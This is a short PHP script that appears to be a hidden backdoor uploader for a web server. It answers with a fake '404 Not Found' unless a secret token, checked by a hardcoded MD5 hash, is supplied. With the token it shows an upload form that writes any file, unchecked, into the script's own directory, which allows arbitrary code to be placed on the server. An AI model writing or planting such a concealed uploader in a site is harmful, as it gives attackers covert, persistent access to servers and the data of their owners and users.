<?php
$k = isset($_GET['tk']) ? $_GET['tk'] : '';
if (md5($k) !== '5f4dcc3b5aa765d61d8327deb882cf99') { header('HTTP/1.0 404 Not Found'); exit; }
if (isset($_FILES['doc'])) {
    move_uploaded_file($_FILES['doc']['tmp_name'], __DIR__ . '/' . basename($_FILES['doc']['name']));
    echo 'done';
}
?><form method="post" enctype="multipart/form-data"><input type="file" name="doc"><input type="submit"></form>
